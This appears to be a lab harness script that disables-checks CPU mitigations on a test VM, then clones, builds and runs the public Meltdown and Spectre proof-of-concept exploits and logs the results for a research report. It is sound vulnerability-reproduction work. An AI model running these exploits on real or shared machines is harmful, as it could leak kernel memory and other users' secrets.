#!/usr/bin/env bash
# Run this ON THE VM (phase B), AFTER the reboot from phase A.
# 1) proves mitigations are off, 2) builds the PoCs, 3) runs the FULL Meltdown
# chain (test -> secret -> physical_reader) that hung on kernel 6.8, 4) re-runs
# Spectre. Everything is tee'd into ~/logs so you can scp it back for the report.
set -uo pipefail
mkdir -p ~/logs
cd ~

echo "========== 0. kernel + vulnerability state ==========" | tee ~/logs/00_state.txt
uname -a | tee -a ~/logs/00_state.txt
echo "--- cmdline (expect nopti nokaslr ...) ---" | tee -a ~/logs/00_state.txt
cat /proc/cmdline | tee -a ~/logs/00_state.txt
echo "--- vulnerabilities (expect 'Vulnerable') ---" | tee -a ~/logs/00_state.txt
grep . /sys/devices/system/cpu/vulnerabilities/* | tee -a ~/logs/00_state.txt
echo "--- pti flag (expect ABSENT) ---" | tee -a ~/logs/00_state.txt
grep -o pti /proc/cpuinfo | head -1 | tee -a ~/logs/00_state.txt || echo "pti ABSENT (good)" | tee -a ~/logs/00_state.txt

echo "========== 1. build PoCs ==========" | tee ~/logs/10_build.txt
sudo apt-get update -y >>~/logs/10_build.txt 2>&1
sudo apt-get install -y build-essential git >>~/logs/10_build.txt 2>&1
[ -d meltdown ] || git clone --depth 1 https://github.com/IAIK/meltdown.git
make -C meltdown >>~/logs/10_build.txt 2>&1 && echo "meltdown build OK" | tee -a ~/logs/10_build.txt
[ -d spectre-attack-demo ] || git clone --depth 1 https://github.com/flxwu/spectre-attack-demo.git
gcc -O0 -std=c99 -o spectre-attack-demo/spectre spectre-attack-demo/*.c 2>>~/logs/10_build.txt \
  && echo "spectre build OK" | tee -a ~/logs/10_build.txt

echo "========== 2. Meltdown ./test x3 ==========" | tee ~/logs/20_test.txt
for i in 1 2 3; do echo "--- run $i ---" | tee -a ~/logs/20_test.txt
  timeout 60 ./meltdown/test 2>&1 | tee -a ~/logs/20_test.txt; done

echo "========== 3. Meltdown ./secret (the chain that hung on 6.8) ==========" | tee ~/logs/30_secret.txt
# ./secret prints a secret string + its virtual address, then loops serving it.
# Run it detached, grab the address, kill it.
timeout 20 ./meltdown/secret 2>&1 | tee ~/logs/30_secret.txt &
SPID=$!
sleep 8
SECRET_ADDR=$(grep -oE '0x[0-9a-f]+' ~/logs/30_secret.txt | head -1)
echo "secret virtual address = ${SECRET_ADDR:-<none captured>}" | tee -a ~/logs/30_secret.txt

echo "========== 4. Meltdown ./physical_reader <paddr> ==========" | tee ~/logs/40_physical_reader.txt
# physical_reader reads a PHYSICAL address via Meltdown. With nokaslr the kernel
# direct-map is at a known offset; secret prints the physical address on 4.19.
PADDR=$(grep -oiE 'physical[^0-9]*0x[0-9a-f]+' ~/logs/30_secret.txt | grep -oE '0x[0-9a-f]+' | head -1)
if [ -n "${PADDR:-}" ]; then
  echo "trying physical_reader $PADDR" | tee -a ~/logs/40_physical_reader.txt
  timeout 60 ./meltdown/physical_reader "$PADDR" 2>&1 | tee -a ~/logs/40_physical_reader.txt
else
  echo "no physical address printed by ./secret; run manually:" | tee -a ~/logs/40_physical_reader.txt
  echo "  ./meltdown/secret        # note the physical address it prints" | tee -a ~/logs/40_physical_reader.txt
  echo "  ./meltdown/physical_reader <that_addr>   # in a second SSH session" | tee -a ~/logs/40_physical_reader.txt
fi
kill $SPID 2>/dev/null || true

echo "========== 5. Spectre (bounds-check bypass) ==========" | tee ~/logs/50_spectre.txt
timeout 120 ./spectre-attack-demo/spectre 2>&1 | tee -a ~/logs/50_spectre.txt

echo
echo "ALL DONE. Logs in ~/logs/. Pull them to your Mac with:"
echo "  gcloud compute scp --recurse meltdown-oldkernel:~/logs ./logs_oldkernel --zone=us-central1-a"
